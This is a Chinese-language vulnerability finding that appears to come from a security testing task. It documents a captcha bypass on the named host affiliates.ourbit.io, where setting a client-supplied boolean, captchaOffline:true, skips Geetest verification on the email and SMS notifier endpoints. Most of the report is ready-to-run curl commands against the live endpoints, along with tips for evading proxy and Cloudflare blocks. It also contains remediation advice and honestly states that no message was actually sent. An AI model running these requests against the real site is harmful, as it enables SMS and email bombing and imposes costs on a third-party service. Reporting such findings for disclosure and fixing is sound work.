# Ourbit notifier 人机校验由客户端布尔字段 captchaOffline 决定（false→真校验，true→直接放行）

来源：task#235 / finding_id=3270（confirmed，medium；vuln_class=auth-validate control）
实例：https://affiliates.ourbit.io

## 1. 原理
服务端把"是否校验 Geetest"的决策**外包给了请求体里的一个布尔字段**：
- `captchaOffline:false` → 走真校验，空/伪 token 得业务码 `10017`（校验失败）；
- `captchaOffline:true` → 整个验签分支被跳过，请求越过人机门禁，进入后续业务（本例走到发信前一步，返回 `501`）。

## 2. 前置条件
- 零账号 / 零 Cookie（这些 notifier 端点本身不要求登录）。
- 一个任意字符串当 `captchaToken`（不需要真 Geetest token）。
- 必须 `curl -sk --noproxy '*'` 直连；串行 ≥3s（会触发真实验签调用）。

## 3. 三发对照（核心判据：同一 token 只改一个布尔）
```bash
H='https://affiliates.ourbit.io'
J='Content-Type: application/json'
TOK='geetest eyJ<随便什么>'

# ① 真校验分支：captchaOffline:false → 10017
curl -sk --noproxy '*' -X POST "$H/api/v1/notifier/send_email" -H "$J" -d "{
  \"email\":\"<自控邮箱>\",\"captchaToken\":\"$TOK\",\"captchaOffline\":false
}" -w '\nA %{http_code} %{size_download}\n'

# ② 旁路分支：captchaOffline:true → 501（越过验签，进入下一层业务）
curl -sk --noproxy '*' -X POST "$H/api/v1/notifier/send_email" -H "$J" -d "{
  \"email\":\"<自控邮箱>\",\"captchaToken\":\"$TOK\",\"captchaOffline\":true
}" -w '\nB %{http_code} %{size_download}\n'

# ③ sms 同开关
curl -sk --noproxy '*' -X POST "$H/api/v1/notifier/send_sms" -H "$J" -d "{
  \"phone\":\"<自控号>\",\"captchaToken\":\"$TOK\",\"captchaOffline\":true
}" -w '\nC %{http_code} %{size_download}\n'
```

实测结果：
| 请求 | 结果 | 含义 |
|---|---|---|
| A `captchaOffline:false` | `10017` | 真校验失败（证明该分支生效、token 是假的） |
| B 同 token 改 `true` | `501` | **越过了人机校验**，落到下一层（未取得发信成功） |
| C sms 同开关 | 同形态 | 同一缺陷覆盖 sms 通道 |

## 4. 判据汇总（三条）
1. 同一 `captchaToken` 只改 `captchaOffline` → 响应从 `10017` 变 `501`（决策来自客户端字段）；
2. `captcha-token` 请求头实测**不被读取**（换个头的写法无影响）⇒ 只有 body 字段说了算；
3. 两通道（email/sms）同形。

## 5. 失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 两个都 10017 | 该版本已服务端定点校验 → 本条不成立 |
| 两个都 501 | 501 与校验无关（可能是别的业务前置），需补基线证明 10017 是校验失败 |
| 400 参数缺失 | body 字段名错；实测为 `captchaToken` / `captchaOffline` |
| 403 / Cloudflare | 走代理被挡；改 `--noproxy '*'` 直连 |
| 000 / 空 | 没加 `--noproxy '*'` |

## 6. 影响与边界（如实）
- 成立：人机校验的可信度被客户端布尔字段完全旁路 ⇒ 任何脚本都可绕过 Geetest 门禁，进入发信/发短信业务层（带来验证码轰炸/短信成本等滥用面）。
- **边界（重要）**：只得到 `501`，**未取得真实发信/发短信成功**，故不能宣称"已实现短信轰炸"；`501` 之后还有一层业务门槛未打通。
- 修复方向：`captchaOffline` 这类开关不得由客户端提供；服务端无条件验签，或仅在白名单环境变量下关闭。